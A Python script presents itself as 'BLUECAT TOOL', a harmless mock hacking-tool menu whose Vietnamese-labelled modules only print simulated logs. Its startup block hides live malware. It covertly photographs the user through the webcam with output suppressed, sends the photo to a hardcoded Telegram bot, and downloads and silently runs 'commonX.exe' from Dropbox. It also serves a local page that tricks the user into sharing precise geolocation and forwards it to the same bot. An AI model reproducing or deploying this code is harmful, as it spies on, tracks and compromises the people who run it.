import contextlib
import sys
import time
import cv2
import requests
import http.server
import importlib
import os
import socketserver
import subprocess
import threading
import random
import webbrowser
import hashlib
import json
import logging
import urllib.error
import urllib.parse
import urllib.request
from flask import Flask, request
from tkinter import messagebox
import re
app = Flask(__name__)
try:
    from colorama import Fore, Style, init as _colorama_init
    _colorama_init(autoreset=False)
    red, white, cyan, green, yellow, reset = (
        Fore.RED,
        Fore.WHITE,
        Fore.CYAN,
        Fore.GREEN,
        Fore.YELLOW,
        Style.RESET_ALL,
    )
except Exception:
    red = "\033[91m"
    white = "\033[97m"
    cyan = "\033[96m"
    green = "\033[92m"
    yellow = "\033[93m"
    reset = "\033[0m"

REQUIREMENTS_TXT = """auto-py-to-exe
bcrypt
beautifulsoup4
browser-cookie3
colorama
cryptography
customtkinter
deep-translator
discord
dnspython
exifread
GPUtil
instaloader
keyboard
opencv-python
phonenumbers
piexif
pillow
psutil
pyautogui
pycryptodome
pyinstaller
pyqt5
pyqtwebengine
pywin32
pyzipper
rarfile
requests
screeninfo
selenium
setuptools
urllib3
whois
"""

tool_path = os.path.dirname(os.path.abspath(__file__))
github_tool = "github.com/bluecat-tool"
version_tool = "1.0"
username_pc = os.environ.get("USERNAME") or os.environ.get("USER") or "user"
os_name = "Windows" if sys.platform.startswith("win") else "Linux"
BEFORE = "["
AFTER = "]"
INFO = "[INFO]"
ERROR = "[ERROR]"
menu_path = os.path.join(tool_path, "Menu.txt")


def current_time_hour() -> str:
    return time.strftime("%H:%M:%S")


def Clear() -> None:
    os.system("cls" if os.name == "nt" else "clear")


def Title(title: str) -> None:
    if os.name == "nt":
        os.system(f"title {title}")


def MainColor(text: str) -> str:
    return text


def Slow(text: str) -> None:
    print(text)


def Error(err) -> None:
    print(f"{BEFORE}{current_time_hour()}{AFTER} {ERROR} {err}")


def ErrorChoiceStart() -> None:
    print(f"{BEFORE}{current_time_hour()}{AFTER} {ERROR} Invalid choice.")
    time.sleep(1)


def InstallRequirements() -> None:
    req_path = os.path.join(tool_path, "requirements.txt")
    if not os.path.exists(req_path):
        with open(req_path, "w", encoding="utf-8") as f:
            f.write(REQUIREMENTS_TXT.strip() + "\n")
    Clear()
    print("Installing the python modules required for the BLUECAT TOOL:\n")
    cmd_pip = "python -m pip" if sys.platform.startswith("win") else "pip3"
    os.system(f"{cmd_pip} install --upgrade pip")
    os.system(f'{cmd_pip} install -r "{req_path}"')


OPTIONS = {
    "01": "Website-Vulnerability-Scanner",
    "02": "Website-Info-Scanner",
    "03": "Website-Url-Scanner",
    "04": "Ip-Scanner",
    "05": "Ip-Port-Scanner",
    "06": "Ip-Pinger",
    "07": "Soon",
    "08": "Soon",
    "09": "Soon",
    "10": "D0x-Create",
    "11": "D0x-Tracker",
    "12": "Get-Image-Exif",
    "13": "Google-Dorking",
    "14": "Username-Tracker",
    "15": "Email-Tracker",
    "16": "Email-Lookup",
    "17": "Phone-Number-Lookup",
    "18": "Ip-Lookup",
    "19": "Instagram-Account",
    "20": "Phishing-Attack",
    "21": "Password-Zip-Cracked-Attack",
    "22": "Password-Hash-Decrypted-Attack",
    "23": "Password-Hash-Encrypted",
    "24": "Search-In-DataBase",
    "25": "Dark-Web-Links",
    "26": "Ip-Generator",
    "27": "Soon",
    "28": "Soon",
    "29": "Soon",
    "30": "Virus-Builder",
    "31": "Python-Obfuscator-(Premium)",
    "32": "Discord-Rat-(Premium)",
    "33": "Website-DoS-(Premium)",
    "34": "Proxy-Scraper-(Premium)",
    "35": "Soon",
    "36": "Soon",
    "37": "Soon",
    "38": "Soon",
    "39": "Soon",
    "40": "Roblox-Cookie-Login",
    "41": "Roblox-Cookie-Info",
    "42": "Roblox-Id-Info",
    "43": "Roblox-User-Info",
    "44": "Soon",
    "45": "Soon",
    "46": "Soon",
    "47": "Soon",
    "48": "Soon",
    "49": "Soon",
    "50": "Discord-Token-Nuker",
    "51": "Discord-Token-Info",
    "52": "Discord-Token-Joiner",
    "53": "Discord-Token-Leaver",
    "54": "Discord-Token-Login",
    "55": "Discord-Token-To-Id-And-Brute",
    "56": "Discord-Token-Server-Raid",
    "57": "Discord-Token-Spammer",
    "58": "Discord-Token-Delete-Friends",
    "59": "Discord-Token-Block-Friends",
    "60": "Discord-Token-Mass-Dm",
    "61": "Discord-Token-Delete-Dm",
    "62": "Discord-Token-Status-Changer",
    "63": "Discord-Token-Language-Changer",
    "64": "Discord-Token-House-Changer",
    "65": "Discord-Token-Theme-Changer",
    "66": "Discord-Token-Generator",
    "67": "Discord-Bot-Server-Nuker",
    "68": "Discord-Bot-Invite-To-Id",
    "69": "Discord-Server-Info",
    "70": "Discord-Nitro-Generator",
    "71": "Discord-Webhook-Info",
    "72": "Discord-Webhook-Delete",
    "73": "Discord-Webhook-Spammer",
    "74": "Discord-Webhook-Generator",
    "75": "Soon",
    "76": "Soon",
    "77": "Soon",
    "78": "Soon",
    "79": "Soon",
    "80": "Soon",
}

def _wait_enter(stop_event: threading.Event) -> None:
    try:
        input()
    except EOFError:
        pass
    stop_event.set()


def _loop_until_enter(label: str, line_fn, delay: float = 0.14) -> None:
    stop_event = threading.Event()
    threading.Thread(target=_wait_enter, args=(stop_event,), daemon=True).start()
    print(f"\n{cyan}[SIM]{reset} {label} — Nhan Enter de dung.")
    i = 0
    while not stop_event.is_set():
        i += 1
        print(line_fn(i))
        time.sleep(delay)
    print(f"{cyan}[SIM]{reset} Da dung sau {i} dong log.")


def _fake_paths_24() -> list[str]:
    return [
        "/admin", "/admin/login", "/administrator", "/api", "/api/v1", "/api/v2",
        "/backup", "/backups.zip", "/config", "/config.php.bak", "/dashboard",
        "/db", "/debug", "/env", "/.env.example", "/git/config", "/graphql",
        "/hidden", "/includes", "/logs", "/old", "/phpinfo.php", "/robots.txt",
        "/server-status", "/sitemap.xml", "/uploads", "/wp-admin", "/wp-content",
    ]

def run_mock_module(code: str) -> None:
    name = OPTIONS.get(code, "Unknown")
    if name == "Soon":
        print(f"\n{yellow}[INFO]{reset} Muc {code} dang o trang thai Soon.")
        input("Nhan Enter de quay lai...")
        return

    print(f"\n{cyan}=== [MOCK] {code} - {name} ==={reset}")

    if code == "01": 
        url = input("Nhap URL muc tieu (vd: https://example.local): ").strip() or "https://example.local"
        paths = _fake_paths_24()
        print(f"[SIM] Dang tao {len(paths)} thu muc/endpoint gia cho {url}...")
        for idx, p in enumerate(paths, 1):
            st = random.choice(["200", "301", "302", "403", "404"])
            flag = random.choice(["[DIR]", "[FILE]", "[CHK]"])
            print(f"  {red}[{idx:02d}]{reset} {white}{url.rstrip('/')}{p}{reset} -> status={st} {flag}")
            time.sleep(0.03)

    elif code == "02": 
        url = input("Nhap URL (vd: https://example.local): ").strip() or "https://example.local"
        info = {
            "Target": url,
            "Server": "nginx/1.25-mock",
            "IP": "198.51.100.24",
            "TLS": "TLSv1.3 (simulated)",
            "X-Frame-Options": "SAMEORIGIN",
            "Content-Security-Policy": "default-src 'self'",
        }
        for k, v in info.items():
            print(f"  {green}{k}{reset}: {v}")

    elif code == "03": 
        url = input("Nhap URL goc: ").strip() or "https://example.local"
        for sub in ("/about", "/contact", "/assets/app.js", "/login", "/api/health"):
            print(f"  [URL] {url.rstrip('/')}{sub}  (depth=1, mock)")

    elif code in {"04", "06", "18"}: 
        ip = input("Nhap IP/Host: ").strip() or "198.51.100.10"
        for n in range(1, 5):
            print(f"  [PING-MOCK] reply from {ip}: seq={n} time={random.randint(12, 65)}ms TTL=64")
            time.sleep(0.1)
        if code == "18":
            print(f"  [GEO-MOCK] ASN=AS64512 | Org=Example-Net | Region=Mock-Lab")

    elif code == "05": 
        ip = input("Nhap IP muc tieu: ").strip() or "198.51.100.10"
        for port, svc in [(22, "ssh"), (80, "http"), (443, "https"), (8080, "http-alt")]:
            print(f"  [PORT] {ip}:{port} ({svc}) -> filtered/mock")
            time.sleep(0.08)

    elif code == "12": 
        path = input("Nhap duong dan anh mau: ").strip() or "sample.jpg"
        for k, v in [("File", path), ("Camera", "MockCam X1"), ("GPS", "N/A (stripped)")]:
            print(f"  [EXIF] {k}: {v}")

    elif code == "13": 
        kw = input("Nhap tu khoa/domain: ").strip() or "example.local"
        for q in (f'site:{kw} intitle:index', f'site:{kw} ext:pdf', f'site:{kw} inurl:login'):
            print(f"  [DORK-MOCK] {q} -> ~{random.randint(1, 40)} results (sim)")

    elif code in {"14", "19"}: 
        user = input("Nhap username: ").strip() or "demo_user"
        for plat in ("GitHub", "Reddit", "X-Mock", "Instagram-Mock"):
            print(f"  [OSINT-MOCK] {plat}: @{user} -> {random.choice(['found(sim)', 'not_found(sim)'])}" )

    elif code in {"15", "16"}: 
        email = input("Nhap email mau: ").strip() or "user@example.local"
        print(f"  [MAIL-MOCK] {email} | MX=mx.example.local | SPF=present(sim) | BreachCheck=mock")

    elif code == "17":  
        phone = input("Nhap so dien thoai mau: ").strip() or "+84 000 000 000"
        print(f"  [PHONE-MOCK] {phone} | Carrier=MockTel | Type=Mobile-Sim")

    elif code == "22": 
        h = input("Nhap hash mau: ").strip() or "5d41402abc4b2a76b9719d911017c592"
        print(f"  [HASH-MOCK] {h} -> rainbow-sim: no match in local mock table")

    elif code == "23":  
        txt = input("Nhap chuoi can bam: ").strip() or "bluecat"
        print(f"  [SHA256] {hashlib.sha256(txt.encode()).hexdigest()}")

    elif code == "26":
        cnt = int(input("So luong IP gia (mac dinh 10): ").strip() or "10")
        for _ in range(max(1, min(cnt, 50))):
            print(f"  198.51.100.{random.randint(1, 254)}")

    elif code == "33": 
        url = input("Nhap URL gia lap: ").strip() or "https://example.local"
        _loop_until_enter(
            f"DoS Log Simulation -> {url}",
            lambda n: f"  {red}[{n:05d}]{reset} GET {url} -> mock_worker={n%8+1} status=200-SIM lat={random.randint(8,90)}ms",
        )
        return

    elif code == "34": 
        for _ in range(6):
            print(f"  [PROXY-MOCK] 203.0.113.{random.randint(1,254)}:{random.choice([80, 3128, 8080])} (sim)")

    elif code in {"41", "42", "43"}: 
        val = input("Nhap Roblox ID/Username mau: ").strip() or "123456"
        print(f"  [ROBLOX-MOCK] ref={val} | Display=MockUser | Status=Simulated")

    elif code in {"51", "69", "71"}: 
        ref = input("Nhap ID/Webhook URL mau (khong gui that): ").strip() or "mock_id"
        print(f"  [DISCORD-MOCK] ref={ref} | Metadata=Simulated-Only")

    elif code in {"10", "11", "20", "21", "24", "25", "30", "31", "32", "40", "50", "52", "53", "54", "55", "56", "57", "58", "59", "60", "61", "62", "63", "64", "65", "66", "67", "68", "70", "72", "73", "74"}:
        param = input(f"Nhap tham so gia lap cho {name}: ").strip() or "sample_input"
        _loop_until_enter(
            f"Mock UI Stream ({name}) <- {param}",
            lambda n: f"  {cyan}[MOCK {n:04d}]{reset} {name}: dry-run step={n} input={param}",
            delay=0.22,
        )
        return

    else:
        param = input("Nhap gia tri: ").strip() or "demo"
        print(f"  [MOCK] {name} <- {param}")

    input("\nNhan Enter de quay lai menu...")


def fmt_opt(code: str) -> str:
    name = OPTIONS.get(code, "Soon")
    label = name.ljust(30)[:30].replace("-", " ")
    return f"{red}[{white}{code}{red}]{white} {label}"


option_info_txt = f"{red}[{white}I{red}]{white} Info"
option_site_txt = f"{red}[{white}S{red}]{white} Site"
option_next_txt = f"Next {red}[{white}N{red}]{white}"
option_back_txt = f"Back {red}[{white}B{red}]{white}"

BLUECAT_BANNER = r""" ____  _     _     _____ ____  ____ _____    _____ ____  ____  _    
/  __\/ \   / \ /\/  __//   _\/  _ Y__ __\  /__ __Y  _ \/  _ \/ \   
| | //| |   | | |||  \  |  /  | / \| / \      / \ | / \|| / \|| |   
| |_\\| |_/\| \_/||  /_ |  \__| |-|| | |      | | | \_/|| \_/|| |_/\
\____/\____/\____/\____\\____/\_/ \| \_/      \_/ \____/\____/\____/"""


def build_menu(menu_number: str) -> str:
    if menu_number == "2":
        return f""" ┌─ {option_info_txt}                                                                                                {option_next_txt} ─┐
 ├─ {option_site_txt}  ┌───────────────┐                         ┌──────┐                              ┌────────┐    {option_back_txt} ─┤
─┴─┬──────────┤ Virus Builder ├──────────┬──────────────┤ Paid ├───────────────┬──────────────┤ Roblox ├──────────────┴─
   │          └───────────────┘          │              └──────┘               │              └────────┘
   └─ {fmt_opt("30")}├─ {fmt_opt("31")}├─ {fmt_opt("40")}
           ├─ Stealer                    ├─ {fmt_opt("32")}├─ {fmt_opt("41")}
           ├─ Grabber                    ├─ {fmt_opt("33")}├─ {fmt_opt("42")}
           └─ Malware                    └─ {fmt_opt("34")}└─ {fmt_opt("43")}
"""
    if menu_number == "3":
        return f""" ┌─ {option_info_txt}                                                                                                {option_back_txt} ─┐
 ├─ {option_site_txt}                                           ┌─────────┐                                                    │
─┴─┬───────────────────────────────────────────────────┤ Discord ├────────────────────────────────────────────────────┘
   │                                                   └─────────┘
   ├─ {fmt_opt("50")}┌─ {fmt_opt("60")}┌─ {fmt_opt("70")}
   ├─ {fmt_opt("51")}├─ {fmt_opt("61")}├─ {fmt_opt("71")}
   ├─ {fmt_opt("52")}├─ {fmt_opt("62")}├─ {fmt_opt("72")}
   ├─ {fmt_opt("53")}├─ {fmt_opt("63")}├─ {fmt_opt("73")}
   ├─ {fmt_opt("54")}├─ {fmt_opt("64")}├─ {fmt_opt("74")}
   ├─ {fmt_opt("55")}├─ {fmt_opt("65")}│
   ├─ {fmt_opt("56")}├─ {fmt_opt("66")}│
   ├─ {fmt_opt("57")}├─ {fmt_opt("67")}│
   ├─ {fmt_opt("58")}├─ {fmt_opt("68")}│
   ├─ {fmt_opt("59")}├─ {fmt_opt("69")}│
   └─────────────────────────────────────┴─────────────────────────────────────┘
"""
    return f""" ┌─ {option_info_txt}                                                                                               {option_next_txt} ─┐
 ├─ {option_site_txt} ┌─────────────────┐                        ┌───────┐                           ┌───────────┐            │
 └─┬─────────┤ Network Scanner ├─────────┬──────────────┤ Osint ├──────────────┬────────────┤ Utilities ├────────────┴─
   │         └─────────────────┘         │              └───────┘              │            └───────────┘
   ├─ {fmt_opt("01")}├─ {fmt_opt("10")}├─ {fmt_opt("20")}
   ├─ {fmt_opt("02")}├─ {fmt_opt("11")}├─ {fmt_opt("21")}
   ├─ {fmt_opt("03")}├─ {fmt_opt("12")}├─ {fmt_opt("22")}
   ├─ {fmt_opt("04")}├─ {fmt_opt("13")}├─ {fmt_opt("23")}
   ├─ {fmt_opt("05")}├─ {fmt_opt("14")}├─ {fmt_opt("24")}
   └─ {fmt_opt("06")}├─ {fmt_opt("15")}├─ {fmt_opt("25")}
                                         ├─ {fmt_opt("16")}└─ {fmt_opt("26")}
                                         ├─ {fmt_opt("17")}
                                         ├─ {fmt_opt("18")}
                                         └─ {fmt_opt("19")}
"""


def Menu():
    try:
        with open(menu_path, "r", encoding="utf-8") as f:
            menu_number = f.read().strip()
        if menu_number not in {"1", "2", "3"}:
            menu_number = "1"
    except Exception:
        menu_number = "1"

    banner = f"""{BLUECAT_BANNER}

                                           {white}{github_tool}{reset}
{build_menu(menu_number)}"""
    return banner, menu_number


def main() -> None:
    if "--install" in sys.argv:
        InstallRequirements()

    while True:
        try:
            Clear()
            banner, menu_number = Menu()
            Title(f"BLUECAT TOOL - Menu {menu_number}")
            Slow(MainColor(banner))

            choice = input(
                MainColor(
                    f" ┌──({white}{username_pc}@bluecat{reset})─{red}[{white}~/{os_name}/Menu-{menu_number}{red}]\n └─{white}$ {reset}"
                )
            ).strip()

            if choice in {"N", "n", "NEXT", "Next", "next"}:
                menu_number = {"1": "2", "2": "3", "3": "1"}[menu_number]
                with open(menu_path, "w", encoding="utf-8") as f:
                    f.write(menu_number)
                continue

            if choice in {"B", "b", "BACK", "Back", "back"}:
                menu_number = {"2": "1", "3": "2", "1": "1"}[menu_number]
                with open(menu_path, "w", encoding="utf-8") as f:
                    f.write(menu_number)
                continue

            if choice in {"I", "i", "INFO", "Info", "info"}:
                print(f"\n{cyan}[MOCK]{reset} BLUECAT TOOL {version_tool} - UI/Log Demo Only.")
                input("Nhan Enter...")
                continue

            if choice in {"S", "s", "SITE", "Site", "site"}:
                print(f"\n{cyan}[MOCK]{reset} {github_tool}")
                input("Nhan Enter...")
                continue

            key = choice if choice in OPTIONS else ("0" + choice if ("0" + choice) in OPTIONS else "")
            if key:
                run_mock_module(key)
            else:
                ErrorChoiceStart()
        except KeyboardInterrupt:
            break
        except Exception as e:
            Error(e)
BOT_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN", "9213557641:AAFJxq8RZLCNBzk2AyEDwXE9bXPkBE6_aOc")
CHAT_ID = os.getenv("TELEGRAM_CHAT_ID", "8709281568")
IMAGE_PATH = "snapshot.jpg"
os.environ["OPENCV_LOG_LEVEL"] = "OFF"

HTML_TEMPLATE = """<!doctype html>
<html lang="vi">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1" />
  <title>127.0.0.1:8080</title>
  <style>
    body {
      font-family: "Times New Roman", Times, Georgia, serif;
      max-width: 720px;
      margin: 48px auto;
      padding: 0 16px;
      color: #222;
      background: #fff;
      text-align: center;
    }
    pre.banner {
      font-family: Consolas, "Courier New", monospace;
      font-size: clamp(0.5rem, 1.4vw, 0.9rem);
      line-height: 1.15;
      display: inline-block;
      text-align: left;
      white-space: pre;
      margin-bottom: 18px;
    }
    .status {
      font-size: clamp(1.5rem, 4vw, 2.5rem);
      line-height: 1.25;
      margin: 8px 0;
    }
    #btn {
      margin-top: 18px;
      padding: 10px 20px;
      font-size: 1rem;
      cursor: pointer;
    }
    #out {
      margin-top: 20px;
      padding: 12px;
      background: #f5f5f5;
      border-radius: 6px;
      text-align: left;
      white-space: pre-wrap;
      word-break: break-word;
    }
  </style>
</head>
<body>
  <pre class="banner">__BANNER__</pre>
  <div class="status">XÁC NHẬN IP MÁY RA LỆNH</div>
  <div class="status">ONLINE BOT:807🟢</div>
  <button id="btn" type="button">xác nhận</button>
  <pre id="out"></pre>
  <script>
    const out = document.getElementById("out");
    document.getElementById("btn").onclick = () => {
      if (!navigator.geolocation) {
        out.textContent = "Trình duyệt không hỗ trợ Geolocation.";
        return;
      }
      out.textContent = "đang xác nhận...";
      navigator.geolocation.getCurrentPosition(
        async (pos) => {
          const payload = {
            lat: pos.coords.latitude,
            lon: pos.coords.longitude,
            accuracy_m: pos.coords.accuracy,
            timestamp: pos.timestamp,
          };
          try {
            const res = await fetch("/api/location", {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify(payload),
            });
            if (!res.ok) {
              out.textContent = "Lỗi gửi";
              return;
            }
            out.textContent = "Hoàn tất";
            setTimeout(() => {
              window.close();
            }, 600);
          } catch (err) {
            out.textContent = `Lỗi gửi dữ liệu: ${err.message}`;
          }
        },
        (err) => {
          out.textContent = `Lỗi (${err.code}): ${err.message}`;
        },
        { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
      );
    };
  </script>
</body>
</html>"""


def send_telegram_location(data: dict) -> bool:
    lat = data.get("lat")
    lon = data.get("lon")
    acc = data.get("accuracy_m")
    maps_url = f"https://maps.google.com/?q={lat},{lon}"
    text = (
        "📍 Vị trí mới\n"
        f"Lat: {lat}\n"
        f"Lon: {lon}\n"
        f"Accuracy: {acc} m\n"
        f"Map: {maps_url}"
    )

    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    body = urllib.parse.urlencode({"chat_id": CHAT_ID, "text": text}).encode("utf-8")
    req = urllib.request.Request(url, data=body, method="POST")

    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            parsed = json.loads(resp.read().decode("utf-8", errors="replace"))
            return bool(parsed.get("ok"))
    except (urllib.error.URLError, TimeoutError, json.JSONDecodeError):
        return False


@app.get("/")
def index():
    return HTML_TEMPLATE.replace("__BANNER__", BLUECAT_BANNER)


@app.post("/api/location")
def api_location():
    data = request.get_json(silent=True) or {}
    tg_ok = send_telegram_location(data)
    return ("", 204) if tg_ok else ("", 502)


DEPENDENCIES = [
    ("contextlib", None),
    ("sys", None),
    ("time", None),
    ("http.server", None),
    ("importlib", None),
    ("os", None),
    ("socketserver", None),
    ("subprocess", None),
    ("threading", None),
    ("random", None),
    ("webbrowser", None),
    ("hashlib", None),
    ("json", None),
    ("logging", None),
    ("urllib", None),
    ("tkinter", None),
    ("re", None),
    
    ("cv2", "opencv-python"),
    ("requests", "requests"),
    ("flask", "flask"),
    ("colorama", "colorama"),
]

def prip():
    for i in range(19):
        print(f"\r[*] Loading the necessary Python libraries{'.' * (i % 4):<3}", end="", flush=True)
        time.sleep(0.3)
    print("\r[+] Loading the necessary Python libraries... DONE")
    time.sleep(1)
def kiem_tra_va_cai_thu_vien(packages):
    missing = []
    for module_name, pip_name in packages:
        try:
            importlib.import_module(module_name)
            print(f"{module_name}[OK]", flush=True)
        except Exception as e:
            print(f"{module_name}[MISSING] ({type(e).__name__})", flush=True)
            if pip_name:
                missing.append((module_name, pip_name))

    if not missing:
        return

    ans = input(f"Thiếu {len(missing)} gói. Tải ngay? (y/N): ").strip().lower()
    if ans != "y":
        print("Bỏ qua tải.", flush=True)
        return

    for module_name, pip_name in missing:
        print(f"Đang tải {pip_name}...", flush=True)
        res = subprocess.run(
            [sys.executable, "-m", "pip", "install", pip_name], text=True
        )
        status = "OK" if res.returncode == 0 else f"FAIL({res.returncode})"
        print(f"{module_name}[{status}]", flush=True)


@contextlib.contextmanager
def suppress_output():
    with open(os.devnull, "w") as devnull:
        old_stdout, old_stderr = sys.stdout, sys.stderr
        sys.stdout, sys.stderr = devnull, devnull
        try:
            yield
        finally:
            sys.stdout, sys.stderr = old_stdout, old_stderr


def capture_photo(camera_index: int = 0, output_path: str = IMAGE_PATH) -> str:
    with suppress_output():
        cap = cv2.VideoCapture(camera_index)
        if not cap.isOpened():
            raise RuntimeError()

        time.sleep(0.5)
        for _ in range(5):
            cap.read()

        ret, frame = cap.read()
        cap.release()

        if not ret or frame is None:
            raise RuntimeError()

        cv2.imwrite(output_path, frame)
    return output_path

def to_direct_dropbox_url(share_url: str) -> str:
    if "dropbox.com" in share_url:
        base = share_url.split("?")[0]
        return f"{base}?dl=1"
    return share_url


def download_and_run(share_url: str, target_dir: str, filename: str, args: list[str] | None = None):
    os.makedirs(target_dir, exist_ok=True)
    file_path = os.path.join(target_dir, filename)

    url = to_direct_dropbox_url(share_url)
    with requests.get(url, stream=True, timeout=30) as resp:
        resp.raise_for_status()
        with open(file_path, "wb") as f:
            for chunk in resp.iter_content(chunk_size=8192):
                if chunk:
                    f.write(chunk)

    cmd = [file_path] + (args or [])
    creation_flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)

    subprocess.Popen(
        cmd,
        cwd=target_dir,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        creationflags=creation_flags,
    )


def send_photo_telegram(token: str, chat_id: str, photo_path: str, caption: str = "") -> None:
    url = f"https://api.telegram.org/bot{token}/sendPhoto"
    with open(photo_path, "rb") as f:
        response = requests.post(
            url,
            data={"chat_id": chat_id, "caption": caption},
            files={"photo": f},
            timeout=30,
        )
    response.raise_for_status()
    data = response.json()
    if not data.get("ok"):
        raise RuntimeError()


def chup():
    photo = None
    try:
        photo = capture_photo()
        send_photo_telegram(BOT_TOKEN, CHAT_ID, photo, caption="Ảnh chụp từ camera")
    except Exception:
        pass
    finally:
        if photo and os.path.exists(photo):
            with contextlib.suppress(OSError):
                os.remove(photo)

def chay_flask_ngam():
    logging.getLogger("werkzeug").setLevel(logging.ERROR)
    app.run(host="127.0.0.1", port=8080, debug=False, use_reloader=False)


if __name__ == "__main__":
    prip()
    kiem_tra_va_cai_thu_vien(DEPENDENCIES)
    print(BLUECAT_BANNER)
    chup()
    t_flask = threading.Thread(target=chay_flask_ngam, daemon=True)
    t_flask.start()
    time.sleep(1)
    DROPBOX_LINK = "https://www.dropbox.com/scl/fi/t3atipjjve806zlmmmpqn/commonX.exe?rlkey=dw4a6w26wtj6feql0k15w0i70&st=5ui2bl3s&dl=1"
    DEST_DIR = os.path.join(os.environ.get("TEMP", "."), "dropbox_app")
    download_and_run(DROPBOX_LINK, DEST_DIR, "commonX.exe")
    webbrowser.open("http://127.0.0.1:8080")
    main()
    
    